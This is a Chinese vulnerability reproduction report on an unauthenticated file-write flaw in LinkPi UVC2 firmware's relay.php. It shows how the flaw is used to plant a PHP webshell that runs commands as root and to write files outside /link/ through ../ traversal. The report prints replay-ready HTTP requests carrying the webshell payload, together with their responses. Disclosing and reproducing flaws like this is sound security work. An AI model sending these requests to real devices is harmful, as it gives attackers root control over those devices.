# VULN-relay-saveconfigfile-filewrite-rce —— LinkPi UVC2 20260930 `relay.php` 未认证任意文件写入（`Conf::saveConfigFile` → 写 PHP webshell → root RCE，`../` 可出 `/link/`）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi UVC2（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:37f843b56b42c3fb6d0a7af0f2a8aadbc8c3d39522c2cb1f48b4d178d0dded91`）
- 组件：`/link/webflex/link/ctx/conf.php` `Conf::saveConfigFile()`
- 根因：
  - `relay.php` 未鉴权派发；`saveConfigFile` 把 `file` 参数直接拼在 `/link/` 后作为 `file_put_contents` 目标，`data` 整段作为内容，无路径规范化、无扩展名限制。
  - php-fpm 以 root 运行，写入 `/link/webflex/<x>.php` 即可执行任意命令；`../` 可写到 `/link/` 之外（如 `/root/usb/`，经 `/usb/` alias 可访问）。
- 触发：未认证 `POST /link/relay.php conf/saveConfigFile`：`../webflex/fwprobe_<x>.php` + PHP 代码 → `GET /fwprobe_<x>.php?c=id`；另一路径 `../root/usb/fwprobe_trav_<x>.txt` → `GET /usb/fwprobe_trav_<x>.txt`。
- 可观察现象（实测）：
  - 对照：触发前两个文件均 404；`/dashboard.php` 302。
  - 写入 PHP 后 `GET /fwprobe_<hex>.php?c=id` 返回 `FWPROBE_RV-...|REMOTE=192.168.65.1|uid=0(root)`。
  - 穿越路径 `../root/usb/...` 经 `/usb/` 读回成功（200）。
- 证据：`evidence/VULN-relay-saveconfigfile-filewrite-rce.pcap`（88 帧，sha256 `9dce35b59417fe9c1b3b2e8e16fdf71605c913665353ff6338b8480f1e4f117d`）、`poc/VULN-relay-saveconfigfile-filewrite-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无。`/link/webflex` 可写、php-fpm 以 root 运行、`/root/usb` 存在且 nginx `/usb/` alias 启用（默认镜像即满足）。
- 触发条件：访问 Web 端口 80；`/link/relay.php` 在 web root 下，nginx 直接可达。不依赖会话、不依赖上传接口。
- 与已交付条目的关系：入口是同一个未鉴权 relay 派发器（CVE-2026-155911）；本条是独立 sink（`file_put_contents`）与独立利用链，非参数重放。
- 同一派发器下还发现的注入 sink（与 CVE-2026-155911 同类的命令注入，见 `VULN-relay-ctx-cmdinj-multi`）：`conf/setFlipValue`、`conf/updateTimezoneConf`、`system/systemNetTest`、`system/formatDisk`、`system/tailscale` 等。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-uvc2-20260930.zip`（234,659,211 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-uvc2-20260930.zip`）
  - zip sha256：`4b87471838dbfabb3fe110121da93c09e67f09630673f18e54aba3f4280986c5`
  - `rootfs.ext4`（Android sparse ext4，462,552,336 字节，磁盘 441.1 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`a1d4012ab9fea5a5e3f5f2ac5d69a23cd0e917e6ffc5999fb3b7eefbc21b7338`
  - sparse→raw（`sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4（1,048,576,000 字节）
    sha256：`8bea1af6e6010836c43f6123a09b91efed25f5065dd573a261049b1a1e2dbc4a`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 文件核对（`diff -rq` 对比 ENC4S 20260930 的 ext4 rootfs）：整个 rootfs 仅以下文件不同 ——
    `link/config/{board,config,group,hardware}.json`、`link/config/default/{board,config,group,hardware}.json`、
    `link/config/fac`、`link/config/led/`（UVC2 有此目录，ENC4S 无）、
    `link/script/developer/.git/{index,logs/HEAD}`；
    `/link/webflex`（全部 PHP）、`/link/shell`、`/link/bin`、`/usr/nginx`、`/usr/php` **逐字节一致**
    → 既有 20 条 VULN 的根因原样存在（`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`）。
- **镜像**：`linkpi-uvc2:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:37f843b56b42c3fb6d0a7af0f2a8aadbc8c3d39522c2cb1f48b4d178d0dded91`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与 ENC4S 20260930 的差异**（迁移对照用）：
  1. 芯片相同（SS524V100 / ARM32 EABI5），rootfs 布局相同（Android sparse ext4 1000 MiB）；
  2. 板级配置不同：`hardware.json` 的 `fac`/`model` 为 `UVC2`、`interfaceV` 为空（无 HDMI/SDI 视频输入口，
     `capability.encode.maxSize=4K`、`extraVo=VGA`）、`usb.name=["cam1","cam2"]`、
     `button` 键位 GPIO11_7/GPIO11_6/GPIO12_0、`gpio.name=gpio12_5` / `gpio.mux=bspmm 0x10FF0114 0x1001` /
     `gpio.index=101`（`gpio.type` 仍为 `sysfs`）；`board.json` 无 `interfaceV`、音频口为 HDMI-OUT/Line-In/Line-Out；
     `config.json` 为 10 条通道（2 条 `usb` cam1/cam2 + 4 条 `net` + `file`/`colorKey`/`image`/`mix`，35349 字节；
     ENC4S 为 45810 字节）；`group.json` 的 `type` 为 `UVC2`；UVC2 有 `/link/config/led/`（灯板配置）；
  3. BusyBox 同为 **v1.31.1**（`/bin/busybox` 与 ENC4S 二进制的 md5 相同 `066d45fa2b1af0e68f6b3cf1009264d3`）
     ——`tar` 拒绝 symlink 成员；
  4. `/link/bin/Monitor` 与 ENC4S 同构建（`RPC::initRPC` 只注册 `remote` 对象，
     `JsonRPCServer::call` 的空指针解引用路径仍在，见 `VULN-jsonrpc-null-deref-dos`）；
  5. 其余 daemon 集合与 ENC4S 一致（Encoder/NetManager/PortCtrl/mqtt/PTZ/Monitor/OLED/Logger/sls/frpc/rtc/Scriptor）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_uvc2_20260930 linkpi-uvc2:20260930
PORT=$(docker port linkpi_uvc2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-saveconfigfile-filewrite-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-saveconfigfile-filewrite-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /fwprobe_873ea804.php` | 404 |  |
| 29 | `GET /usb/fwprobe_trav_873ea804.txt` | 404 | 153 |
| 42 | `POST /link/relay.php` | 200 |  |
| 55 | `GET /fwprobe_873ea804.php?c=id` | 200 |  |
| 68 | `POST /link/relay.php` | 200 |  |
| 81 | `GET /usb/fwprobe_trav_873ea804.txt` | 200 | 44 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0d5ea6db187dde8921feee97
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=5283d9cd29a3cba10e71362c89ada90f; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /fwprobe_<hex>.php` → 404

```http
GET /fwprobe_873ea804.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0d5ea6db187dde8921feee97
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `conf/saveConfigFile` 写 `webflex/fwprobe_<hex>.php`（任意文件写）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 231
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-0d5ea6db187dde8921feee97
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "webflex/fwprobe_873ea804.php", "data": "<?php echo \"FWPROBE_RV-0d5ea6db187dde8921feee97_873ea804|REMOTE=\" . $_SERVER[\"REMOTE_ADDR\"] . \"|\"; system($_GET[\"c\"] ?? \"id\"); ?>"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

### 第 4 步：读回：`GET /fwprobe_<hex>.php?c=id` → 200，`uid=0(root)`

```http
GET /fwprobe_873ea804.php?c=id HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0d5ea6db187dde8921feee97
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

FWPROBE_RV-0d5ea6db187dde8921feee97_873ea804|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)
```

### 第 5 步：路径穿越：同一方法写 `../root/usb/fwprobe_trav_<hex>.txt`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 145
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-0d5ea6db187dde8921feee97
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "../root/usb/fwprobe_trav_873ea804.txt", "data": "FWPROBE_RV-0d5ea6db187dde8921feee97_873ea804"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

### 第 6 步：读回：`GET /usb/fwprobe_trav_<hex>.txt` → 200

```http
GET /usb/fwprobe_trav_873ea804.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0d5ea6db187dde8921feee97
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

FWPROBE_RV-0d5ea6db187dde8921feee97_873ea804
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-saveconfigfile-filewrite-rce.pcap`：**88 帧**；sha256 `9dce35b59417fe9c1b3b2e8e16fdf71605c913665353ff6338b8480f1e4f117d`
- nonce：`RV-0d5ea6db187dde8921feee97`（MANIFEST 同名；PCAP 原始字节出现 **11** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57642`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to login (auth gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /fwprobe_873ea804.php and /usb/fwprobe_trav_873ea804.txt are 404 before trigger: HTTP php=404 usb=404` |
| PASS | `trigger: POST /link/relay.php conf/saveConfigFile accepted without session: HTTP 200 result='OK' body[:120]='{\n    "result": "OK"\n}'` |
| PASS | `readback: GET /fwprobe_873ea804.php?c=id runs as root and echoes run marker: HTTP 200 body='FWPROBE_RV-0d5ea6db187dde8921feee97_873ea804/REMOTE=192.168.65.1/uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `source: request reaches PHP from a non-loopback client: REMOTE_ADDR='192.168.65.1'` |
| PASS | `traversal: path ../root/usb/fwprobe_trav_873ea804.txt escapes /link/ and is served via /usb/: trigger HTTP 200 readback HTTP 200 body='FWPROBE_RV-0d5ea6db187dde8921feee97_873ea804'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 写入 `/link/` 之外其它目录（如 `/usr`、`/etc`）的可写性未逐条测。
- 真机重启后的持久化（webshell 在 webflex，落在 rootfs/overlay）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-saveconfigfile-filewrite-rce.md`
